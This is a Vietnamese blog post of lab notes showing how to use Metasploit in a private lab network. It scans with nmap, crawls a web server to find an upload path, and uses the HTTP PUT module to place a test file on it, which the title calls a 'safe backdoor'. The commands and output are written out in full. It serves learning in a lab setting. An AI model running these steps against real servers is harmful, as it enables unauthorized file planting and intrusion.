---
title: "LAB D5 - Web Crawler trong MSF - HTTP và cách upload safe BACKDOOR"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "Db\\nmap -sS -sV -P 80 10.0.2.7"
draft: false
---30 Tháng Năm 2021

10:20 CH

Msfdb init

Msfconsole -q

Db\_nmap -sS -sV -P 80 10.0.2.7

Services -s http -O 2

Search http type:auxiliary

Use auxiliary/scanner/http/cramler

Set RHOSTS 10.0.2.4

Set RPORT 8585

Tìm link upload

Sau đó tạo file ngoài desktop để upload

Use auxiliary/scanner/http/http\_put

Option s

Set Put /root/Desktop/test.txt

Set FILENAME test.txt

Set PATH /uploads

Set RHOSTS 10.0.2.4

Set RPORT 8585

options

Run

Thực hành:

B1: khởi chạy msfdb, và msfconsole -q

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-10.png)

B2 scanner port bằng nmap

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-11.png)

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-12.png)

Search http type:auxiliary

Use auxiliary/scanner/http/cramler

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-13.png)

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-14.png)

Run

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-15.png)

Sau khi run chúng ta thấy được link upload file lên server, copy link dán vào trình duyệt

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-16.png)

Chúng ta sẽ tiến hành upload file lên srv:

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-17.png)

Đầu tiên tạo file rồi chúng ta trở lại terminal tiến hành uploads

msf6 auxiliary(scanner/http/http\_put) > set PUT /root/Desktop/uploadhttp.txt

PUT => /root/Desktop/uploadhttp.txt

msf6 auxiliary(scanner/http/http\_put) > set FILENAME uploadhttp.txt

FILENAME => uploadhttp.txt

msf6 auxiliary(scanner/http/http\_put) > set PATH /uploads

PATH => /uploads

msf6 auxiliary(scanner/http/http\_put) > set RHOSTS 10.0.2.4

RHOSTS => 10.0.2.4

msf6 auxiliary(scanner/http/http\_put) > set RPORT 8585 RPORT => 8585

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-18.png)

msf6 auxiliary(scanner/http/http\_put) > run

\[+\] File uploaded: http://10.0.2.4:8585/uploads/uploadhttp.txt

\[\*\] Scanned 1 of 1 hosts (100% complete)

\[\*\] Auxiliary module execution completed

msf6 auxiliary(scanner/http/http\_put) >

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-19.png)

Quay trở lại trình duyệt f5 kiểm tra file đã uploads chưa.

![](/images/lab-d5-web-crawler-trong-msf-http-va-cach-upload-safe-backdoor-anh-20.png)

Như vậy chúng ta đã uploads được file hết sức nguy hiểm@@.
